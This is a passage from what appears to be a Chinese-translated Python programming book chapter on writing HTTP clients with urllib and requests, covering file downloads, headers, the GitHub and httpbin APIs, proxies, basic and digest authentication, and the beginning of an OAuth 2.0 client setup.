opener.addheaders = [('User-agent', USER_AGENT)]
```

## 使用 urllib.request 下载文件

在下面的脚本中，我们可以看到如何使用 `urlretrieve()` 和 `urlopen()` 方法下载文件。你可以在 `urllib.request` 文件夹内的 `download_file.py` 文件中找到以下代码：

```python
import urllib.request
print("starting download....")
url="https://www.python.org/static/img/python-logo.png"
urllib.request.urlretrieve(url, "python.png")
with urllib.request.urlopen(url) as response:
    print("Status:", response.status)
    print( "Downloading python.png")
    with open("python.png", "wb" ) as image:
        image.write(response.read())
```

在上面的代码中，我们直接使用了 `urlretrieve()` 方法。下载文件的另一个选项是使用 `urlopen()` 方法。

有时你想要获取非文本文件，例如图像或视频文件。方法是打开 URL 并使用 `read()` 方法将文档的全部内容下载到一个字符串中，然后将该信息写入文件。你可以在 `urllib.request` 文件夹内的 `urllib_request_download_file.py` 文件中找到以下代码：

```python
import urllib.request, urllib.parse, urllib.error
file_gz = urllib.request.urlopen('http://ftp.debian.org/debian/dists/stable/contrib/Contents-all.gz').read()
file = open('Contents-all.gz', 'wb')
file.write(file_gz)
file.close()
```

上面的脚本读取一个文件，读取它从网络接收的所有数据，并将其存储在 `file_gz` 变量中。然后它打开文件并将数据写入磁盘。`open()` 函数的 `wb` 参数以写模式打开一个二进制文件。

下面的脚本尝试以 10000 字节的块下载文件。你可以在 `urllib.request` 文件夹内的 `urllib_request_download_file_bytes.py` 文件中找到以下代码：

```python
import urllib.request, urllib.parse, urllib.error
file_gz = urllib.request.urlopen('http://ftp.debian.org/debian/dists/stable/contrib/Contents-all.gz')
file = open('Contents-all.gz', 'wb')
file_size = 0
while True:
    bytes = file_gz.read(10000)
    if len(bytes) < 1:
        break
    file_size = file_size + len(bytes)
    file.write(bytes)
print(file_size, 'bytes copied')
file.close()
```

执行上面的脚本时，我们可以看到在文件下载过程中传输的字节数：

```
$ python urllib_request_download_file_bytes.py
57319 bytes copied
```

我们刚刚学习了如何使用 `urllib.request` 模块下载文件。接下来，我们将学习如何使用该模块处理异常。

## 使用 urllib.request 处理异常

应始终检查状态码，以便在出现问题时，我们的系统能够做出适当响应。`urllib` 包通过在遇到与请求相关的问题时引发异常来帮助我们检查状态码。现在让我们了解如何捕获这些异常并以有用的方式处理它们。你可以在 `urllib.request` 文件夹内的 `urllib_exceptions.py` 文件中找到以下代码：

```python
import urllib.error
from urllib.request import urlopen
try:
    urlopen('https://www.ietf.org/rfc/rfc0.txt')
except urllib.error.HTTPError as exception:
    print('Exception:', exception)
    print('Status:', exception.code)
    print('Reason', exception.reason)
    print('Url', exception.url)
```

在这里，我们使用 `urllib.request` 模块通过其 URL 访问互联网文件。如果 URL 不存在，则会引发 `urllib.error.URLError` 异常。上面脚本的输出如下：

```
$ python urllib_exceptions.py
Exception: HTTP Error 404: Not Found
Status: 404
Reason Not Found
Url https://www.ietf.org/rfc/rfc0.txt
```

在上面的脚本中，它引发异常是因为 URL 不正确。请记住，`urllib.request` 允许我们测试网站或 Web 服务的响应，并且是实现需要自定义请求的 HTTP 客户端的好选择。现在你已经了解了使用 `urllib.request` 模块构建 HTTP 客户端的基础知识，让我们继续学习如何使用 `requests` 模块构建 HTTP 客户端。

## 使用 requests 构建 HTTP 客户端

能够与基于 HTTP 的 RESTful API 进行交互，在任何编程语言的项目中都是一项日益常见的任务。在 Python 中，我们也可以选择使用 `requests` 模块以简单的方式与 REST API 进行交互。在本节中，我们将回顾使用 Python `requests` 包与基于 HTTP 的 API 进行交互的不同方式。

Python 生态系统中进行 HTTP 请求的最佳选项之一是 `requests` 模块。你可以使用 `pip` 命令以简单直接的方式在系统中安装 `requests` 库：

```
$ pip install requests
```

要在我们的脚本中测试该库，只需像导入其他模块一样导入它即可。基本上，`requests` 是 `urllib.request` 以及其他 Python 模块的封装，它通过简单的方法提供 REST 结构，因此我们有 `get`、`post`、`put`、`update`、`delete`、`head` 和 `options` 方法，这些都是与 RESTful API 交互所需的所有方法。

该模块的实现形式非常简单。例如，使用 `requests` 进行 GET 查询如下所示：

```python
>>> import requests
>>> response = requests.get('http://www.python.org')
```

如我们所见，`requests.get()` 方法返回一个响应对象。在这个对象中，你将找到与我们请求的响应相对应的所有信息。以下是响应对象的主要属性：

- **response.status_code**：这是服务器返回的 HTTP 状态码。
- **response.content**：在这里我们可以找到服务器响应的内容。
- **response.json()**：如果响应是 JSON，此方法会将字符串序列化并返回一个包含相应 JSON 结构的字典结构。如果未收到 JSON 响应，该方法会触发异常。

在下面的脚本中，我们也可以通过 `python.org` 域的响应对象查看这些属性。`response.headers` 语句提供了 Web 服务器响应的头部信息。基本上，响应是一个对象字典，我们可以使用 `items()` 方法以键值格式进行迭代。你可以在 `requests` 文件夹内的 `requests_headers.py` 文件中找到以下代码：

```python
import requests, json
domain = input("Enter the hostname http://")
response = requests.get("http://"+domain)
print(response.json)
print("Status code: "+str(response.status_code))
print("Headers response: ")
for header, value in response.headers.items():
    print(header, '-->', value)
print("Headers request : ")
for header, value in response.request.headers.items():
    print(header, '-->', value)
```

在上面脚本的输出中，我们可以看到脚本正在为 `python.org` 域执行。在执行的最后一行，我们可以注意到 `User-Agent` 头部中存在 `python-requests`。

```
$ python requests_headers.py
Enter the hostname http://www.python.org
<bound method Response.json of <Response [200]>>
Status code: 200
Headers response:
Connection --> keep-alive
Content-Length --> 50991
Server --> nginx
Content-Type --> text/html; charset=utf-8
X-Frame-Options --> DENY
Via --> 1.1 vegur, 1.1 varnish, 1.1 varnish
Accept-Ranges --> bytes
Date --> Sun, 20 Nov 2022 21:20:30 GMT
Age --> 1245
X-Served-By --> cache-iad-kiad7000025-IAD, cache-mad22033-MAD
X-Cache --> HIT, HIT
X-Cache-Hits --> 309, 1
X-Timer --> S1668979230.497214,VS0,VE2
Vary --> Cookie
Strict-Transport-Security --> max-age=63072000; includeSubDomains
Headers request :
User-Agent --> python-requests/2.28.1
Accept-Encoding --> gzip, deflate, br
```

Accept --> */*
Connection --> keep-alive

类似地，我们可以从对象响应字典中仅获取键（keys）。你可以在 requests 文件夹内的 `requests_headers_keys.py` 文件中找到以下代码：

```python
import requests
if __name__ == "__main__":
    domain = input("Enter the hostname http://")
    response = requests.get("http://"+domain)
    for header in response.headers.keys():
        print(header + ":" + response.headers[header])
```

在下面的示例中，我们将获取一个作为参数传递的网站的 `robots.txt` 文件。你可以在 requests 文件夹内的 `read_robots_file.py` 文件中找到以下代码：

```python
import requests
import sys
def main(url):
    robot_url = f'{url}/robots.txt'
    response = requests.get(robot_url)
    print(response.text)
if __name__ == "__main__":
    url = sys.argv[1]
    main(url)
```

在某个域名上执行前面的脚本时，我们通过使用 requests 模块发起 get 请求来查看 `robots.txt` 文件的内容。

```
$ python read_robots_file.py http://www.python.org
# Directions for robots.  See this URL:
# http://www.robotstxt.org/robotstxt.html
# for a description of the file format.
User-agent: HTTrack
User-agent: puf
User-agent: MSIECrawler
Disallow: /
# The Krugle web crawler (though based on Nutch) is OK.
User-agent: Krugle
Allow: /
Disallow: /~guido/orlijn/
Disallow: /webstats/
# No one should be crawling us with Nutch.
User-agent: Nutch
Disallow: /
# Hide old versions of the documentation and various large sets of files.
User-agent: *
Disallow: /~guido/orlijn/
Disallow: /webstats/
```

现在，让我们通过一个示例来看看如何使用 requests 模块从一个 URL 获取图像和链接。

## 使用 requests 从 URL 获取图像和链接

在下面的示例中，我们将使用 requests 和 shutil 模块来提取图像和链接。从 URL 下载图像的简便方法是使用 shutil 模块的 `copyfileobj()` 方法。你可以在 requests 文件夹内的 `request_download_image.py` 文件中找到以下代码：

```python
import shutil
import requests
url = 'https://www.python.org/static/img/python-logo@2x.png'
response = requests.get(url, stream=True)
with open('python.png', 'wb') as out_file:
    shutil.copyfileobj(response.raw, out_file)
```

在前面的脚本中，我们使用 requests 模块从 URL 获取图像，并使用 shutil 将原始响应作为文件复制到文件系统。

在下面的示例中，我们使用 GitHub API 来获取关于特定仓库的信息。你可以在 requests 文件夹内的 `request_github_repository.py` 文件中找到以下代码：

```python
import requests
response = requests.get('https://api.github.com/users/packt')
print(response.url)
print(response.text)
```

当你执行前面的脚本时，你应该会看到与 Packt GitHub 仓库关联的 URL：

```
$ python requests_github_repository.py
https://api.github.com/users/packt
{"login":"packt","id":6986181,"node_id":"MDQ6VXNlcjY5ODYxODE=","avatar_url":"https://avatars.githubusercontent.com/u/6986181?v=4","gravatar_id":"","url":"https://api.github.com/users/packt","html_url":"https://github.com/packt","followers_url":"https://api.github.com/users/packt/followers","following_url":"https://api.github.com/users/packt/following{/other_user}","gists_url":"https://api.github.com/users/packt/gists{/gist_id}","starred_url":"https://api.github.com/users/packt/starred{/owner}{/repo}","subscriptions_url":"https://api.github.com/users/packt/subscriptions","organizations_url":"https://api.github.com/users/packt/orgs","repos_url":"https://api.github.com/users/packt/repos","events_url":"https://api.github.com/users/packt/events{/privacy}","received_events_url":"https://api.github.com/users/packt/received_events","type":"User","site_admin":false,"name":null,"company":null,"blog":"","location":null,"email":null,"hireable":null,"bio":null,"twitter_username":null,"public_repos":1,"public_gists":0,"followers":7,"following":0,"created_at":"2014-03-18T11:00:26Z","updated_at":"2016-02-27T14:48:21Z"}
```

在下面的示例中，我们使用 GitHub API 在用户的仓库中搜索一个术语。你可以在 requests 文件夹内的 `search_repositories_github.py` 文件中找到以下代码：

```python
SEARCH_URL_BASE = 'https://api.github.com/users'
import argparse
import requests
import json
def search_repository(author, search_for='homepage'):
    url = "%s/%s/repos" %(SEARCH_URL_BASE, author)
    print("Searching Repo URL: %s" %url)
    result = requests.get(url)
    results=[]
    if(result.ok):
        repo_info = json.loads(result.text or result.content)
        result = "No result found!"
        for repo in repo_info:
            for key,value in repo.items():
                if search_for in str(value):
                    results.append(value)
    return results
```

在前面的代码中，我们定义了一个函数，该函数接受作者和要在仓库中搜索的词作为参数。

```python
if __name__ == '__main__':
    parser = argparse.ArgumentParser(description='Github search')
    parser.add_argument('--author', action="store", dest="author",
required=True)
    parser.add_argument('--search_for', action="store", dest="search_for",
required=True)
    given_args = parser.parse_args()
    results = search_repository(given_args.author, given_args.search_for)
    if isinstance(results, list):
        print("Got result for '%s'..." %(given_args.search_for))
        for value in results:
            print("%s" %(value))
    else:
        print("Got result for %s: %s" %(given_args.search_for, result))
```

我们继续实现主程序，该程序允许我们添加作者和搜索词的参数。从这个主程序中，我们使用这些参数调用上面定义的函数，并以列表形式获取结果。

```
$ python search_repositories_github.py --author packt --search_for book
Searching Repo URL: https://api.github.com/users/packt/repos
Got result for 'book'...
bookrepository
packt/bookrepository
https://github.com/packt/bookrepository
https://api.github.com/repos/packt/bookrepository
https://api.github.com/repos/packt/bookrepository/forks
https://api.github.com/repos/packt/bookrepository/keys/{key_id}
https://api.github.com/repos/packt/bookrepository/collaborators/{
collaborator}
https://api.github.com/repos/packt/bookrepository/teams
https://api.github.com/repos/packt/bookrepository/hooks
https://api.github.com/repos/packt/bookrepository/issues/events{/number}
https://api.github.com/repos/packt/bookrepository/events
https://api.github.com/repos/packt/bookrepository/assignees{/user}
https://api.github.com/repos/packt/bookrepository/branches{/branch}
https://api.github.com/repos/packt/bookrepository/tags
https://api.github.com/repos/packt/bookrepository/git/blobs{/sha}
https://api.github.com/repos/packt/bookrepository/git/tags{/sha}
https://api.github.com/repos/packt/bookrepository/git/refs{/sha}
https://api.github.com/repos/packt/bookrepository/git/trees{/sha}
https://api.github.com/repos/packt/bookrepository/statuses/{sha}
https://api.github.com/repos/packt/bookrepository/languages
https://api.github.com/repos/packt/bookrepository/stargazers
https://api.github.com/repos/packt/bookrepository/contributors
https://api.github.com/repos/packt/bookrepository/subscribers
https://api.github.com/repos/packt/bookrepository/subscription
https://api.github.com/repos/packt/bookrepository/commits{/sha}
https://api.github.com/repos/packt/bookrepository/git/commits{/sha}
https://api.github.com/repos/packt/bookrepository/comments{/number}
https://api.github.com/repos/packt/bookrepository/issues/comments{/number}
https://api.github.com/repos/packt/bookrepository/contents/{+path}
https://api.github.com/repos/packt/bookrepository/compare/{base}...{head}
https://api.github.com/repos/packt/bookrepository/merges
https://api.github.com/repos/packt/bookrepository/{archive_format}{/ref}
https://api.github.com/repos/packt/bookrepository/downloads
https://api.github.com/repos/packt/bookrepository/issues{/number}
https://api.github.com/repos/packt/bookrepository/pulls{/number}
https://api.github.com/repos/packt/bookrepository/milestones{/number}
https://api.github.com/repos/packt/bookrepository/notifications{?since,all,participating}
https://api.github.com/repos/packt/bookrepository/labels{/name}
https://api.github.com/repos/packt/bookrepository/releases{/id}
https://api.github.com/repos/packt/bookrepository/deployments
git://github.com/packt/bookrepository.git
git@github.com:packt/bookrepository.git
https://github.com/packt/bookrepository.git
https://github.com/packt/bookrepository
```

## 使用 REST API 发出请求

要使用此模块测试请求，我们可以使用以下服务 https://httpbin.org，并尝试这些请求，分别执行每种类型。在所有情况下，执行以获取所需输出的代码都是相同的；唯一会改变的是请求类型和发送到服务器的数据：

![](img/94718076aff7986b25e38f5571b77c9e_158_0.png)

> https://httpbin.org/ 提供了一项服务，允许你通过预定义的端点，使用 get、post、patch、put 和 delete 方法来测试 REST 请求。

如果我们向 http://httpbin.org/get URL 发出请求，我们会得到 JSON 格式的响应：

```json
{
    "args": {},
    "headers": {
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
        "Accept-Encoding": "gzip, deflate",
        "Accept-Language": "es-ES,es;q=0.8,en-US;q=0.5,en;q=0.3",
        "Host": "httpbin.org",
        "Upgrade-Insecure-Requests": "1",
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:102.0) Gecko/20100101 Firefox/102.0",
        "X-Amzn-Trace-Id": "Root=1-637aa192-489498a0092b23fc0cb5b36c"
    },
    "origin": "185.255.105.40",
    "url": "http://httpbin.org/get"
}
```

在前面的输出中，我们可以看到 httpbin.org 服务中 get 端点的 JSON 格式响应。你可以在 requests 文件夹内的 testing_api_rest_get_method.py 文件中找到以下代码：

```python
import requests, json
response = requests.get("http://httpbin.org/get",timeout=5)
print("HTTP Status Code: " + str(response.status_code))
print(response.headers)
if response.status_code == 200:
    results = response.json()
    for result in results.items():
        print(result)
    print("Headers response: ")
    for header, value in response.headers.items():
        print(header, '-->', value)
    print("Headers request : ")
    for header, value in response.request.headers.items():
        print(header, '-->', value)
    print("Server:" + response.headers['server'])
else:
    print("Error code %s" % response.status_code)
```

执行前面的代码时，你应该会看到输出中包含请求和响应获取的头部信息。响应头部将类似于 JSON 格式中获得的输出。

通过 GET 请求，我们可以轻松地验证服务是否正在运行并返回有效响应。与在 URL 中发送数据的 GET 方法不同，POST 方法允许我们在请求体中向服务器发送数据。

例如，假设我们有一个使用表单注册用户的服务，其中必须传递一个 ID 和电子邮件。此信息将通过 data 属性以字典结构传递。POST 方法需要一个名为 data 的额外字段，我们通过该字段发送一个包含所有将通过相应方法发送到服务器的元素的字典。

在这个例子中，我们将模拟通过 POST 请求发送 HTML 表单，就像浏览器在向网站发送表单时所做的那样。表单数据始终以键值字典格式发送。POST 方法在 https://httpbin.org/#/HTTP_Methods/post_post 服务中可用：

![](img/94718076aff7986b25e38f5571b77c9e_160_0.png)

在下面的例子中，我们定义了一个 data 字典，我们将其与 POST 方法一起使用，以键值格式在请求体中传递数据：

```python
>>> requests.post('https://httpbin.org/post', data = {'key':'value'})
```

此外，我们使用一个特定的头部以 JSON 格式向服务器发送信息。在这种情况下，我们可以使用 headers 参数添加自己的头部或修改现有的头部。你可以在 requests 文件夹内的 testing_api_rest_post_method.py 文件中找到以下代码：

```python
import requests,json
data_dictionary = {"id": "0123456789"}
headers = {"Content-Type" : "application/json","Accept":"application/json"}
response = requests.post("http://httpbin.org/post",data=data_dictionary,headers=headers,json=data_dictionary)
print("HTTP Status Code: " + str(response.status_code))
print(response.headers)
if response.status_code == 200:
    results = response.json()
    for result in results.items():
        print(result)
    print("Headers response: ")
    for header, value in response.headers.items():
        print(header, '-->', value)
    print("Headers request : ")
    for header, value in response.request.headers.items():
        print(header, '-->', value)
    print("Server:" + response.headers['server'])
else:
    print("Error code %s" % response.status_code)
```

在前面的代码中，除了使用 POST 方法外，我们还将要发送给服务器的数据作为 data 属性中的参数传递。当你运行前面的脚本时，你将收到以下输出：

```
$ python testing_api_rest_post_method.py
HTTP Status Code: 200
{'Date': 'Sun, 20 Nov 2022 22:21:21 GMT', 'Content-Type': 'application/json', 'Content-Length': '471', 'Connection': 'keep-alive', 'Server': 'gunicorn/19.9.0', 'Access-Control-Allow-Origin': '*', 'Access-Control-Allow-Credentials': 'true'}
('args', {})
('data', 'id=0123456789')
('files', {})
('form', {})
('headers', {'Accept': 'application/json', 'Accept-Encoding': 'gzip, deflate, br', 'Content-Length': '13', 'Content-Type': 'application/json', 'Host': 'httpbin.org', 'User-Agent': 'python-requests/2.28.1', 'X-Amzn-Trace-Id': 'Root=1-637aa861-693fe9783bafcdd82efeb8c7'})
('json', None)
('origin', '185.255.105.40')
('url', 'http://httpbin.org/post')
Headers response:
Date --> Sun, 20 Nov 2022 22:21:21 GMT
Content-Type --> application/json
Content-Length --> 471
Connection --> keep-alive
Server --> gunicorn/19.9.0
Access-Control-Allow-Origin --> *
Access-Control-Allow-Credentials --> true
Headers request :
User-Agent --> python-requests/2.28.1
Accept-Encoding --> gzip, deflate, br
Accept --> application/json
Connection --> keep-alive
Content-Type --> application/json
Content-Length --> 13
Server:gunicorn/19.9.0
```

在前面脚本的输出中，我们可以看到响应对象包含了在 data 字典对象中发送的 ID。此外，我们还可以看到与 application/json 内容类型相关的头部，以及 **user agent** 头部，我们可以看到该头部被设置为 python-request/2.28.1 的值，这对应于我们正在使用的 requests 模块的版本。

## 使用 requests 管理代理

requests 模块提供了一个有趣的功能，即可以通过代理或介于我们的内部网络和外部网络之间的中间机器发出请求。代理的定义方式如下：

```python
>>> proxy = {"protocol":"ip:port"}
```

要通过代理发出请求，我们使用 get() 方法的 proxies 属性：

```python
>>> response = requests.get(url,headers=headers,proxies=proxy)
```

proxy 参数必须以字典的形式传递，也就是说，你需要创建一个字典，其中我们指定协议以及代理监听的 IP 地址和端口：

```python
>>> import requests
>>> http_proxy = "http://<ip_address>:<port>"
>>> proxy_dictionary = { "http" : http_proxy}
>>> requests.get("http://domain.com", proxies=proxy_dictionary)
```

如果我们需要通过中间机器从内部网络发出请求，前面的代码可能会很有用。为此，有必要知道这台机器的 IP 地址和端口。

## 使用 requests 管理异常

与其他模块相比，requests 模块以不同的方式处理错误。在下面的例子中，我们看到 requests 模块如何生成一个 **404 错误**，表明它找不到请求的资源：

```python
>>> response = requests.get('http://www.google.com/pagenotexists')
>>> response.status_code
404
```

要查看内部生成的异常，我们可以使用 `raise_for_status()` 方法：

```python
>>> response.raise_for_status()
requests.exceptions.HTTPError: 404 Client Error
```

如果向一个不存在的主机发出请求，并且在超时发生后，我们会得到一个 `ConnectionError` 异常：

```python
>>> response = requests.get('http://url_not_exists')
requests.exceptions.ConnectionError: HTTPConnectionPool(host='url_not_exists', port=80): Max retries exceeded with url: / (Caused by NewConnectionError('<urllib3.connection.HTTPConnection object at 0x7f0a58525780>: Failed to establish a new connection: [Errno -2] Name or service not known',))
```

与 urllib 相比，requests 模块使得在 Python 中使用 HTTP 请求变得更加容易。除非你有使用 urllib 的要求，否则我建议在你的 Python 项目中使用 requests。

既然你已经了解了使用 requests 模块构建 HTTP 客户端的基础知识，让我们继续学习 HTTP 认证机制以及它们在 Python 中是如何实现的。

## 使用 Python 的认证机制

我们今天使用的大多数 Web 服务都需要某种认证机制，以确保用户的凭据是有效的，可以访问它们。

在本节中，我们将学习如何在Python中实现身份验证。HTTP协议原生支持三种认证机制：

- **HTTP基本认证**：将用户名/密码对作为base64编码字符串传输。
- **HTTP摘要认证**：此机制使用MD5加密用户、密钥和域的哈希值。
- **HTTP持有者认证**：此机制使用基于access_token的认证。使用此类认证最流行的协议之一是OAuth。在以下URL中，我们可以找到该协议支持的不同Python库：https://oauth.net/code/python/。

Python通过requests模块支持这两种机制。然而，这两种方法的主要区别在于，基本认证仅编码而不加密数据，而摘要认证则以MD5格式加密用户信息。让我们在接下来的小节中更详细地了解这些机制。

## 使用requests模块进行HTTP基本认证

**HTTP基本认证**是一种简单的机制，允许你在HTTP资源上实现基本认证。其主要优点是在Apache Web服务器上易于实现，使用标准的Apache指令和httpasswd工具。

这种方法的问题在于，使用Wireshark嗅探器很容易从用户那里提取凭据，因为信息是以明文形式发送的。从攻击者的角度来看，解码Base64格式的信息可能很容易。如果客户端知道某个资源受此机制保护，则可以在**Authorization**头中使用base编码发送登录名和密码。

基本访问认证假设用户名和密码将标识客户端。当浏览器客户端首次访问使用此认证的站点时，服务器会响应一个401类型响应，其中包含WWW-Authenticate标签、Basic值和受保护的域名。

假设我们有一个受此类型认证保护的URL，我们可以使用requests模块中的HTTPBasicAuth类。在以下脚本中，我们使用此类以元组形式提供用户凭据。你可以在requests文件夹内的basic_authentication.py文件中找到以下代码：

```
import requests
from requests.auth import HTTPBasicAuth
from getpass import getpass

username=input("Enter username:")
password = getpass()
response = requests.get('https://api.github.com/user',
auth=HTTPBasicAuth(username,password))
print('Response.status_code:'+ str(response.status_code))
if response.status_code == 200:
    print('Login successful :'+response.text)
```

在前面的代码中，我们使用HTTPBasicAuth类，使用用户提供的用户名和密码数据在GitHub服务上进行身份验证。

执行前面的脚本时，如果凭据不正确，它将返回401状态码。如果凭据正确，它将返回200状态码以及我们正在测试的用户信息。

```
$ python basic_authentication.py
Enter username:jmortega
Password:
Response.status_code:200
Login successful:{"login":"jmortega","id":4352324,"node_id":"MDQ6VXNlcjQzNTIzMjQ=","avatar_url":"https://avatars.githubusercontent.com/u/4352324?v=4","gravatar_id":"","url":"https://api.github.com/users/jmortega",...}
```

在前面的输出中，登录成功，它返回状态码200以及GitHub服务上用户的信息和用户可以访问的GitHub API相关URL。

## 使用requests模块进行HTTP摘要认证

**HTTP摘要认证**是HTTP协议中用于改进基本认证过程的一种机制。

此类认证使用MD5协议，该协议最初主要用于数据加密。如今，从加密角度来看，其算法被认为是不安全的，主要用于支持某些认证方法。

MD5通常用于加密用户信息以及密钥和域，尽管也可以使用其他算法（如SHA）及其不同变体来提高安全性。

基于摘要的访问认证扩展了基本访问认证，它使用单向哈希加密算法（MD5）首先加密认证信息，然后添加一个唯一的连接值。

客户端浏览器在计算哈希格式的密码响应时使用此值。尽管密码通过使用加密哈希被混淆，并且使用唯一值可以防止重放攻击，但登录名是以明文形式发送到服务器的。重放攻击是一种网络攻击形式，其中有效的数据传输被恶意重复或延迟。

假设我们有一个受此类型认证保护的URL，我们可以使用requests.auth子模块中可用的HTTPDigestAuth，如下所示：

```
>>> import requests
>>> from requests.auth import HTTPDigestAuth
>>> response = requests.get(protectedURL,
    auth=HTTPDigestAuth(user,passwd))
```

在以下脚本中，我们使用认证服务http://httpbin.org/digest-auth/auth/user/pass来测试摘要认证以访问受保护资源的摘要认证。该脚本与前面的基本认证脚本类似。主要区别在于我们通过受保护URL发送用户名和密码的部分。你可以在requests文件夹内的digest_authentication.py文件中找到以下代码：

```
import requests
from requests.auth import HTTPDigestAuth
from getpass import getpass
user=input("Enter user:")
password = getpass()
url = 'http://httpbin.org/digest-auth/auth/user/pass'
response = requests.get(url, auth=HTTPDigestAuth(user, password))
print("Headers request : ")
for header, value in response.request.headers.items():
    print(header, '-->', value)
print('Response.status_code:'+ str(response.status_code))
if response.status_code == 200:
    print('Login successful :'+str(response.json()))
    print("Headers response: ")
    for header, value in response.headers.items():
        print(header, '-->', value)
```

在前面的脚本中，我们使用httpbin服务来演示如何使用HTTPDigestAuth类传递用户名和密码参数。如果我们执行前面的脚本并输入*用户和密码凭据*，我们将得到以下输出，状态码为200，其中我们可以看到与成功登录相关的JSON字符串：

```
$ python digest_authentication.py
Enter user:user
Password:
Headers request :
User-Agent --> python-requests/2.28.1
Accept-Encoding --> gzip, deflate, br
Accept --> */*
Connection --> keep-alive
Cookie --> stale_after=never; fake=fake_value
Authorization --> Digest username="user", realm="me@kennethreitz.com", nonce="fb63985adf60b417385c8b572320a243", uri="/digest-auth/auth/user/pass", response="1f54150d5845fb21bb7540fac323627b", opaque="7bfdbb97d7f9c469b529ed43efac03c6", algorithm="MD5", qop="auth", nc=00000001, cnonce="352e8fd6d3e89d80"
Response.status_code:200
Login successful :{'authenticated': True, 'user': 'user'}
Headers response:
Date --> Mon, 21 Nov 2022 20:19:26 GMT
Content-Type --> application/json
Content-Length --> 47
Connection --> keep-alive
Server --> gunicorn/19.9.0
Set-Cookie --> fake=fake_value; Path=/, stale_after=never; Path=/
Access-Control-Allow-Origin --> *
Access-Control-Allow-Credentials --> true
```

在前面的输出中，我们可以看到在**Authorization**头中，请求正在发送与摘要和所使用算法相关的信息。如果使用用户名和密码的授权正确，服务将返回以下**JSON**输出。

```
{
    "authenticated": true,
    "user": "user"
}
```

如果我们输入*不正确的用户名或密码*，我们将得到以下输出，状态码为401：

```
$ python digest_authentication.py
Enter user:user
Password:
Headers request :
User-Agent --> python-requests/2.28.1
Accept-Encoding --> gzip, deflate, br
Accept --> */*
Connection --> keep-alive
Cookie --> stale_after=never; fake=fake_value
Authorization --> Digest username="user", realm="me@kennethreitz.com", nonce="2df0a3e9d3a6f610ccf7284f68478d7d", uri="/digest-auth/auth/user/pass", response="4ab930d004258ef3c9f92354c617b842", opaque="0ba016f4ff382c541e958088fcfc5c8b", algorithm="MD5", qop="auth", nc=00000001, cnonce="8d48c6854830939c"
Response.status_code:401
```

查看接收到的头信息，我们看到在status_code字段中，我们收到了对应于未授权访问的代码401。在本节中，我们回顾了requests模块如何良好地支持这两种认证机制。接下来，我们将继续使用requests-oauthlib模块实现OAuth客户端。

## 使用requests-oauthlib模块在Python中实现OAuth客户端

OAuth 2.0是一个用于API授权的开放标准，它允许我们在网站之间共享信息，而无需共享身份。这是当今Google、Microsoft、Twitter、GitHub和LinkedIn等大公司使用的机制。

此协议包括将用户身份验证委托给管理账户的服务，因此是该服务授予第三方应用程序访问权限。OAuth 2.0标准简化了相关方面，例如认证API消费者、请求其授权执行特定操作以及提供识别任务流中相关方的工具。

在OAuth 2.0官方网站https://oauth.net上，你可以找到此框架的所有技术细节，以及如何在你的网页中实现它，以便为你的用户提供更便捷的登录方式。

## OAuth 角色

OAuth 的基本工作原理是将用户的认证权限委托给管理这些账户的服务，从而由服务本身向第三方应用程序授予访问权限。在 OAuth 2.0 中，有多个角色将参与此过程。在定义 OAuth 的协议中，我们可以识别出 4 个主要角色：

1.  **资源所有者：** 资源所有者是授权特定应用程序访问其账户并执行某些任务的用户。访问权限根据用户在授权过程中授予的范围进行限制。
2.  **客户端：** 客户端是希望访问该用户账户的应用程序。在访问之前，它必须获得用户的授权，并且该授权必须由 API 进行验证。
3.  **资源服务器：** 资源服务器是存储用户账户的服务器。
4.  **授权服务器：** 授权服务器负责处理授权请求。它验证用户身份，并向客户端应用程序颁发一系列访问令牌。

## OAuth 工作流程

OAuth 中的授权过程区分了以下预定义的流程或授权类型，可用于需要授权的应用程序：

-   **授权码：** 客户端请求资源所有者登录授权服务器。然后，资源所有者与授权码一起被重定向回客户端。授权服务器使用此授权码向客户端颁发访问令牌。
-   **隐式授权：** 此授权过程与我们刚才讨论的授权码授权非常相似，但复杂度较低，因为授权服务器直接颁发访问令牌。
-   **资源所有者密码凭证：** 在这种情况下，资源所有者直接将其访问数据委托给客户端，这直接违背了 OAuth 的基本原则，但减少了资源所有者的工作量。
-   **客户端凭证：** 此授权过程特别简单，用于客户端希望访问没有所有者或不需要授权的数据时。

下面描述的流程是代表 OAuth 协议的通用流程：

1.  客户端应用程序请求授权以访问用户的资源服务。
2.  如果用户授权此请求，应用程序将收到一个授权许可。
3.  应用程序向授权服务器（API）请求访问令牌，出示其身份和先前授予的权限。
4.  如果客户端应用程序的身份被服务正确识别，并且授权许可有效，授权服务器（API）将向应用程序颁发访问令牌。此步骤完成授权过程。
5.  应用程序向资源服务器（API）请求资源，并出示相应的访问令牌。
6.  如果访问令牌有效，资源服务器（API）将资源交付给应用程序。

首先发生的是，应用程序通过使用允许它的服务之一请求授权以访问用户数据。然后，如果用户授权此请求，应用程序将收到一个访问授权，它必须与服务器正确验证，如果验证通过，服务器将向请求访问的应用程序颁发一个令牌，以便其获得访问权限。如果在任何步骤中，用户拒绝访问或服务器检测到错误，应用程序将无法访问并会显示错误消息。

## 使用 requests_oauthlib 实现客户端

requests-oauthlib，https://pypi.org/project/requests-oauthlib，是一个帮助我们在 Python 中实现 OAuth 客户端的模块。该模块将两个主要组件粘合在一起：requests 包和 oauthlib。在你的虚拟环境中，你可以使用以下命令安装它：

```
$ pip install requests_oauthlib
```

以下示例旨在使用 GitHub 服务并注册一个应用程序，该应用程序允许我们获取凭证以授权使用该应用程序。第一步，在 **Developer settings**（https://github.com/settings/developers）选项中的 **OAuth Apps** 部分，我们可以创建我们的测试应用程序。

第 4 章

145

![](img/94718076aff7986b25e38f5571b77c9e_171_0.png)

图 4.3：在 GitHub 服务中创建 OAuth 应用

创建应用程序时，我们必须输入应用程序名称、主页 URL 和 **Authorization** 回调 URL。

## 注册新的 OAuth 应用程序

**Application name** *

demo

用户会识别和信任的内容。

**Homepage URL** *

http://www.python.org

你的应用程序主页的完整 URL。

**Application description**

应用程序描述是可选的

这将显示给你的应用程序的所有用户。

**Authorization callback URL** *

http://www.python.org

你的应用程序的回调 URL。阅读我们的 [OAuth 文档](https://docs.github.com/en/apps/oauth-apps/building-oauth-apps/authorizing-oauth-apps) 以获取更多信息。

-   [ ] 启用设备流程

图 4.4：在 GitHub 服务中创建 OAuth 应用

创建测试应用程序后，我们可以生成一个客户端密钥，以授权我们的应用程序访问该服务。

## 客户端密钥

![](img/94718076aff7986b25e38f5571b77c9e_172_0.png)

